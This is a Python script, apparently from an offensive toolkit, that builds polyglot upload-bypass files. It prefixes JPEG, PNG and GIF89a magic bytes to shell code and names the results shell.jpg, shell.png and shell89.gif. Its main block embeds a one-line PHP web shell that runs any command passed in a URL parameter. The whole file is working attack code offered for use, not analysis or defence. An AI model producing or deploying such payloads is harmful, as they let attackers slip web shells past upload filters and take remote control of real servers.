"""
Magic Bytes Payload Generator
Creates files with magic byte headers for bypass
"""

import json
import os
from typing import Dict, Tuple


class MagicBytesGenerator:
    """Generate magic bytes bypass payloads"""
    
    def __init__(self, config_path: str = None):
        if config_path is None:
            config_path = os.path.join(
                os.path.dirname(os.path.dirname(os.path.dirname(__file__))),
                'config', 'payloads.json'
            )
        
        with open(config_path, 'r', encoding='utf-8') as f:
            self.config = json.load(f)
        
        self.magic_bytes = self.config.get('magic_bytes', {})
    
    def _decode_magic_bytes(self, magic_string: str) -> bytes:
        if magic_string.startswith('\\x'):
            parts = magic_string.split('\\x')[1:]
            return bytes([int(part[:2], 16) for part in parts if part])
        elif magic_string.startswith('%'):
            return magic_string.encode('latin-1')
        else:
            return magic_string.encode('latin-1')
    
    def generate_jpeg_payload(self, shell_code: str) -> Tuple[bytes, str]:
        magic = self._decode_magic_bytes(self.magic_bytes.get('jpeg', ''))
        payload = magic + b' ' + shell_code.encode('utf-8')
        return payload, "shell.jpg"
    
    def generate_png_payload(self, shell_code: str) -> Tuple[bytes, str]:
        magic = self._decode_magic_bytes(self.magic_bytes.get('png', ''))
        payload = magic + b' ' + shell_code.encode('utf-8')
        return payload, "shell.png"
    
    def generate_gif89a_payload(self, shell_code: str) -> Tuple[bytes, str]:
        magic = self._decode_magic_bytes(self.magic_bytes.get('gif89a', ''))
        payload = magic + b' ' + shell_code.encode('utf-8')
        return payload, "shell89.gif"
    
    def generate_all(self, shell_code: str) -> Dict[str, Tuple[bytes, str]]:
        return {
            'jpeg': self.generate_jpeg_payload(shell_code),
            'png': self.generate_png_payload(shell_code),
            'gif89a': self.generate_gif89a_payload(shell_code)
        }


if __name__ == "__main__":
    generator = MagicBytesGenerator()
    shell_code = "<?php system($_GET['cmd']); ?>"
    payloads = generator.generate_all(shell_code)
    for file_type, (payload, filename) in payloads.items():
        print(f"{file_type}: {filename} - {len(payload)} bytes")